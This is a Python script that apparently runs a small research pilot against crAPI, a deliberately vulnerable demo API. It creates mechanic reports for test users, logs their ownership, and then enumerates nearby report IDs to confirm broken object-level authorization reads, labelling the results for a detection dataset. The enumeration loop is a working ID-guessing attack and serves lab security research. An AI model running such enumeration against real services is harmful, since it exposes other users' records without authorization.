#!/usr/bin/env python3
"""Small real crAPI workflow/ownership feasibility pilot, never an ML benchmark.

All traffic enters the existing mTLS gateway/BFF. No attack header, policy
update, direct backend port or invented owner/deny labels are used.
"""
import argparse
import hashlib
import json
from pathlib import Path
import subprocess
import time


def report_id(body):
    value = (body.get("response_from_mechanic_api") or {}).get("id")
    if value is None or isinstance(value, bool) or not str(value).isdigit() or int(value) <= 0:
        raise ValueError("Application did not return a valid created report ID")
    return int(value)


def report_matches(body, vin):
    return isinstance(body, dict) and isinstance(body.get("vehicle"), dict) and body["vehicle"].get("vin") == vin


class Client:
    def __init__(self, config, out):
        self.config, self.out = config, out
        self.sequence = 0

    def request(self, user, method, path, payload=None, phase="setup"):
        self.sequence += 1
        c = self.config
        cmd = ["curl", "--silent", "--show-error", "--max-time", "30", "--cacert", c["ca"],
               "--cert", c["cert"], "--key", c["key"], "--resolve", c["resolve"],
               "--cookie", c["jars"][user], "--request", method,
               "--write-out", "\n%{http_code}", c["base"] + path]
        if payload is not None:
            cmd += ["--header", "Content-Type: application/json", "--data-binary", "@-"]
        start = time.time()
        result = subprocess.run(cmd, input=json.dumps(payload) if payload is not None else None,
                                text=True, capture_output=True, timeout=35)
        text, _, status = result.stdout.rpartition("\n")
        try:
            code, body = int(status), json.loads(text)
        except (ValueError, json.JSONDecodeError):
            code, body = int(status) if status.isdigit() else 0, {}
        row = {"sequence": self.sequence, "user": user, "method": method, "path": path,
               "phase": phase, "start": start, "end": time.time(), "http_code": code,
               "response_sha256": hashlib.sha256(text.encode()).hexdigest(), "curl_exit": result.returncode}
        with (self.out / "requests.jsonl").open("a") as file:
            file.write(json.dumps(row) + "\n")
        if result.returncode or code == 0:
            raise RuntimeError("Transport failed; no bypass/retry to another entry point")
        return code, body, row


def run(config, out):
    if (out / "requests.jsonl").exists():
        raise ValueError("Preserve earlier pilot; do not retry under the same experiment")
    out.mkdir(parents=True, exist_ok=True)
    client = Client(config, out)
    owned, reports, evidence = {}, {}, []
    for user in config["jars"]:
        code, vehicles, row = client.request(user, "GET", "/identity/api/v2/vehicle/vehicles")
        if code != 200 or not isinstance(vehicles, list) or not vehicles or not vehicles[0].get("vin"):
            raise RuntimeError("Cannot verify an owned vehicle through the authenticated application")
        owned[user] = vehicles[0]["vin"]
        for vehicle in vehicles:
            if vehicle.get("uuid"):
                evidence.append({"source": "application_owner_endpoint", "resource_type": "vehicle",
                                 "resource_id": vehicle["uuid"], "observed_at": row["end"],
                                 "valid_until": row["end"] + 1800, "complete_policy": False,
                                 "grants": [{"user": user, "actions": ["read"]}],
                                 "evidence_sha256": row["response_sha256"]})
    # Persist actual owner evidence before any attack attempts; it is not a victim label list.
    (out / "entitlements.jsonl").write_text("".join(json.dumps(r) + "\n" for r in evidence))
    for user in config["jars"]:
        code, mechanics, _ = client.request(user, "GET", "/workshop/api/mechanic/")
        choices = mechanics.get("mechanics", []) if isinstance(mechanics, dict) else []
        if code != 200 or not choices or not choices[0].get("mechanic_code"):
            raise RuntimeError("Mechanic discovery failed through the BFF")
        reports[user] = []
        for _ in range(2):
            code, body, row = client.request(user, "POST", "/workshop/api/merchant/contact_mechanic", {
                "mechanic_code": choices[0]["mechanic_code"], "vin": owned[user],
                "problem_details": "Kiem tra bao duong dinh ky", "mechanic_api": config["mechanic_api"],
                "repeat_request_if_failed": False, "number_of_repeats": 1})
            if code != 200:
                raise RuntimeError("Report creation failed under frozen policy; no policy change or plaintext fallback")
            rid = report_id(body)
            code, report, response = client.request(user, "GET", f"/workshop/api/mechanic/mechanic_report?report_id={rid}")
            if code != 200 or not report_matches(report, owned[user]):
                raise RuntimeError("Created report did not match the creator's application-verified VIN")
            reports[user].append(rid)
            evidence.append({"source": "application_authenticated_creation", "resource_type": "mechanic_report",
                             "resource_id": str(rid), "observed_at": response["end"],
                             "valid_until": response["end"] + 1800, "complete_policy": False,
                             "grants": [{"user": user, "actions": ["read"]}],
                             "evidence_sha256": response["response_sha256"],
                             "creation_response_sha256": row["response_sha256"]})
    # Finish all entitlement collection before enumeration; no offline outcome labels enter it.
    (out / "entitlements.jsonl").write_text("".join(json.dumps(r) + "\n" for r in evidence))
    # Legitimate repeated multi-object reads: both IDs were created by this same user.
    labels = []
    for user, ids in reports.items():
        for _ in range(3):
            for rid in ids:
                code, body, row = client.request(user, "GET", f"/workshop/api/mechanic/mechanic_report?report_id={rid}", phase="legitimate_multi_object")
                if code != 200 or not report_matches(body, owned[user]):
                    raise RuntimeError("Legitimate multi-object read failed quality verification")
                labels.append({"sequence": row["sequence"], "label": "benign", "verification": "own_created_report_and_owned_vin"})
    # Enumerate only around the attacker's OWN discovered ID; foreign IDs are used solely to verify outcomes offline.
    owners = {rid: user for user, ids in reports.items() for rid in ids}
    confirmed = 0
    for user, ids in reports.items():
        origin = ids[0]
        candidates = [rid for rid in range(max(1, origin - 4), origin + 5) if rid not in ids]
        for rid in candidates:
            code, body, row = client.request(user, "GET", f"/workshop/api/mechanic/mechanic_report?report_id={rid}", phase="enumeration_attempt")
            owner = owners.get(rid)
            success = bool(owner and owner != user and code == 200 and report_matches(body, owned[owner]))
            confirmed += success
            labels.append({"sequence": row["sequence"], "label": "confirmed_BOLA" if success else "unverified_attempt",
                           "verification": "foreign_created_report_and_verified_foreign_vin" if success else "not_counted_as_benign_or_success"})
    (out / "labels-offline.json").write_text(json.dumps(labels, indent=2))
    result = {"role": "workflow_feasibility_pilot_not_ML_confirmation", "created_reports": sum(map(len, reports.values())),
              "verified_legitimate_reads": sum(r["label"] == "benign" for r in labels),
              "confirmed_BOLA_reads": confirmed, "entitlement_records": len(evidence),
              "entitlement_limitation": "Owner grants only; nonowner authorization remains UNKNOWN; complete sharing/delegation policy unavailable",
              "no_policy_changes": True, "all_entry_requests_via_existing_mTLS_BFF": True}
    (out / "pilot.json").write_text(json.dumps(result, indent=2))
    if not confirmed:
        raise RuntimeError("No actual report BOLA verified; do not call this a successful attack dataset")
    return result


if __name__ == "__main__":
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--config", required=True, type=Path)
    parser.add_argument("--out", required=True, type=Path)
    args = parser.parse_args()
    try:
        print(json.dumps(run(json.loads(args.config.read_text()), args.out), indent=2))
    except Exception as error:
        args.out.mkdir(parents=True, exist_ok=True)
        (args.out / "failure.json").write_text(json.dumps({"status": "BLOCKED_OR_FAILED", "reason": str(error)}, indent=2))
        raise
